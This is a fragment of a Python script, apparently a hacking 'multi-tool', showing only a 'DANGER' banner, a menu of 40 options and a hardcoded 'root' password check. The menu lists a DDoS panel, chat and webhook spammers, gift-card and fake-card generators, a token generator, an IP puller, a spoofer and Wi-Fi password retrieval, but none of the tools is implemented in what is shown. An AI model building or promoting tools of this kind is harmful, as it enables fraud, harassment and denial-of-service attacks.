                print(f'\n    {s}\t\t\t\t\t\t\t██████╗  █████╗ ███╗   ██╗ ██████╗ ███████╗██████╗ \n    {f}\t\t\t\t\t\t\t██╔══██╗██╔══██╗████╗  ██║██╔════╝ ██╔════╝██╔══██╗\n    {s}\t\t\t\t\t\t\t██║  ██║███████║██╔██╗ ██║██║  ███╗█████╗  ██████╔╝\n    {f}\t\t\t\t\t\t\t██║  ██║██╔══██║██║╚██╗██║██║   ██║██╔══╝  ██╔══██╗\n    {s}\t\t\t\t\t\t\t██████╔╝██║  ██║██║ ╚████║╚██████╔╝███████╗██║  ██║\n    {f}\t\t\t\t\t\t\t╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝\n    {s}                                                                                                           \t\t           \t\t\t\t            \n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n[1] Nitro Generator\t\t [10] Amazon Card Gen\t\t [19] Password Generator\t [28] Fake Info Gen            [38] DDos Panel\n[2] Phonenumber Generator\t [11] Steam Card Gen\t\t [20] Random IP Generator\t [29] Fake Card Gen            [39] Fake Profile\n[3] Youtube Downloader  \t [12] Netflix Card Gen\t\t [21] Token Generator\t\t [30] Paypal Card Gen          [40] Wifi Scanner\n[4] Chat Spammer\t\t [13] Fortnite Card Gen\t         [22] Webhook Spammer\t\t [31] Ebay Card Gen             \n[5] Auto Clicker\t\t [14] Xbox Card Gen\t\t [23] IP Address Lookup\t\t [32] IP Puller                        \n[6] IP Pinger\t\t \t [15] Visual ETH Miner \t         [24] NMAP Scanner               [33] Spoofer\n[7] IP Tracer\t\t \t [16] Proxy Checker\t\t [25] Image Downloader           [34] IP Port Pinger\n[8] Visual BTC Miner        \t [17] Proxy Scraper\t\t [26] Spotify Downloader         [35] IP To Host   \n[9] Roblox Card Gen              [18] QR Code Gen\t\t [27] URL Shorten                [36] Wifi Passwords           \n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n                ')
                enter_pass = input('Password Here [>>>] ')
                try:
                    if enter_pass == 'root':
                        clear()
                        is_logged_in = True
                        MAIN_MENU()
                    else:
                        sleep(1)
                        clear()
                        continue
                    if not enter_pass == 'q':
                        pass
                    os._exit()
                except:
                    pass
    try:
        enter_password()
    except:
        pass
except:
    pass